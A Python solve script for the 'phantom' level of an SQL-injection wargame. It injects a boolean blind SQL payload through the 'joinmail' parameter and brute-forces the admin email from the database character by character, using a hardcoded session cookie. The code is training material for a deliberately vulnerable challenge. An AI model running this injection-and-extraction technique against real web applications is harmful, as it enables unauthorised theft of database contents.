import requests
import re
import string

url = "https://los.rubiya.kr/chall/phantom_e2e30eaf1c0b3cb61b4b72a932c849fe.php"

cookies = {'PHPSESSID': 'hlg7hj4bu7glbgn5fqj4dtajfn'}

def leak(payload):
    res = requests.get(url, params={
        'joinmail': f"' || (select {payload} from (select * from prob_phantom)a where no=1)) #"
    }, cookies=cookies)

    resp = re.findall(r'115.66.44.102</td><td>([^<]+)</td>', res.text)[-1].strip()

    return resp == '1'

length = 0

while True:
    print("Trying:", length)

    if leak(f'length(hex(email))={length}'):
        print("Length:", length)
        break

    length += 1

charset = string.digits + string.ascii_lowercase
email = '61646d696e5f7365637572655f656d61696c407275626979612e6b72'

while len(email) < length:
    for char in charset:
        print("Trying:", char, '|', email)

        if leak(f"hex(email) like '{email}{char}%'"):
            email += char
            break

email = bytes.fromhex(email).decode()
print("Email:",  email)

res = requests.get(url, params={'email': email}, cookies=cookies)

if "clear" in res.text.lower():
    print("> Success")